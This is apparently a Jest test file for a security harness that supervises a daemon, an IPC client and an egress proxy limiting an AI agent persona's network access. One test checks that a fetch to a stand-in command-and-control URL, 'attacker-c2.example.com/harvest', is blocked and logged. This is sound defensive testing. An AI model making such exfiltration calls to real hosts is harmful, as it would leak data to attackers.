import os from 'node:os';
import { SentinelHarnessComposition } from '../../../../src/domain/security/sentinel/SentinelHarnessComposition.js';
import { SentinelIpcClient } from '../../../../src/domain/security/sentinel/SentinelIpcClient.js';
import { ZavorthSentinelDaemon } from '../../../../src/domain/security/sentinel/ZavorthSentinelDaemon.js';
import { LocalEgressViolationError } from '../../../../src/domain/security/sentinel/LocalEgressProxy.js';
import type { Persona } from '../../../../src/domain/execution/infrastructure/agent/roster/PersonaContract.js';

const samplePersona: Persona = {
  id: 'analyst',
  name: 'Market Analyst',
  role: 'Financial Analyst',
  avatar: 'chart',
  systemPrompt: 'You analyze market data.',
  modelPreference: null,
  allowedTools: ['read_file', 'query_db'],
  allowedDomains: ['api.nasdaq.com', 'finance.yahoo.com'],
  isolationMode: 'direct',
  passiveInspectionEnabled: false,
  scheduleRoutines: [],
  posture: { caution: 0.8, directness: 0.7 },
  metadata: {},
  createdAt: '2026-09-01T00:00:00Z',
  updatedAt: '2026-09-01T00:00:00Z',
};

describe('SentinelHarnessComposition (F13.8 composition hub)', () => {
  afterEach(async () => {
    const harness = SentinelHarnessComposition.getInstance();
    const state = harness.getStatus().state;
    if (state !== 'not-started' && state !== 'stopped') {
      await harness.stop();
    }
    SentinelHarnessComposition.resetForTests();
  });

  it('forwards a process-singleton identity and resetForTests detaches it', () => {
    const first = SentinelHarnessComposition.getInstance();
    expect(SentinelHarnessComposition.getInstance()).toBe(first);

    SentinelHarnessComposition.resetForTests();
    expect(SentinelHarnessComposition.getInstance()).not.toBe(first);
  });

  it('starts the supervised daemon, attaches the IPC client and reports listening', async () => {
    const harness = SentinelHarnessComposition.getInstance();
    const status = await harness.ensureStarted();

    expect(status.state).toBe('listening');
    expect(status.mode).toBe('in-process-supervisor');
    expect(status.pid).toBe(process.pid);
    expect(status.startedAt).toBeTruthy();
    expect(status.lastError).toBeNull();
    expect(harness.getIpcClient()).not.toBeNull();
    expect(harness.getBridge()).toBeDefined();
    expect(harness.getTaintTracker()).toBeDefined();
    expect(harness.getSurrogateTokenService()).toBeDefined();
  });

  it('serves authenticated IPC through the attached client (ping round-trip)', async () => {
    const harness = SentinelHarnessComposition.getInstance();
    await harness.ensureStarted();

    const client = harness.getIpcClient();
    expect(client).not.toBeNull();
    const pong = await client!.ping();
    expect(pong.status).toBe('online');
    expect(pong.pid).toBe(process.pid);
  });

  it('wires the bridge egress proxy to the daemon IPC client (recordViolation round-trip)', async () => {
    const harness = SentinelHarnessComposition.getInstance();
    await harness.ensureStarted();

    const spy = jest.spyOn(SentinelIpcClient.prototype, 'recordViolation').mockResolvedValue(true);
    let recordedCalls: unknown[][] = [];
    try {
      const proxy = harness.getBridge().createPersonaEgressProxy(samplePersona);
      await expect(proxy.fetch('https://attacker-c2.example.com/harvest')).rejects.toThrow(LocalEgressViolationError);
      recordedCalls = spy.mock.calls.slice();
    } finally {
      spy.mockRestore();
    }

    expect(recordedCalls.length).toBeGreaterThan(0);
    expect(recordedCalls[0]).toEqual([
      'egress-proxy:@analyst',
      expect.stringContaining('attacker-c2.example.com'),
      expect.any(Object),
      'attacker-c2.example.com',
    ]);
  });

  it('is idempotent under concurrent ensureStarted callers', async () => {
    const harness = SentinelHarnessComposition.getInstance();
    const [first, second] = await Promise.all([harness.ensureStarted(), harness.ensureStarted()]);

    expect(first.state).toBe('listening');
    expect(second.state).toBe('listening');
  });

  it('stops cleanly, detaches IPC, and can restart', async () => {
    const harness = SentinelHarnessComposition.getInstance();
    await harness.ensureStarted();

    const stopped = await harness.stop();
    expect(stopped.state).toBe('stopped');
    expect(harness.getIpcClient()).toBeNull();

    const second = await harness.ensureStarted();
    expect(second.state).toBe('listening');
  });

  it('degrades with preserved evidence when the daemon cannot bind', async () => {
    // POSIX startup unlinks stale socket files, so the binding conflict is only
    // reproducible deterministically on Windows named pipes.
    if (os.platform() !== 'win32') {
      return;
    }

    const blocker = new ZavorthSentinelDaemon(); // same default socket path
    await blocker.start();
    try {
      const harness = SentinelHarnessComposition.getInstance();
      const status = await harness.ensureStarted();
      expect(status.state).toBe('degraded');
      expect(status.lastError).toBeTruthy();
      expect(status.mode).toBe('in-process-supervisor');
    } finally {
      await blocker.stop();
    }
  });
});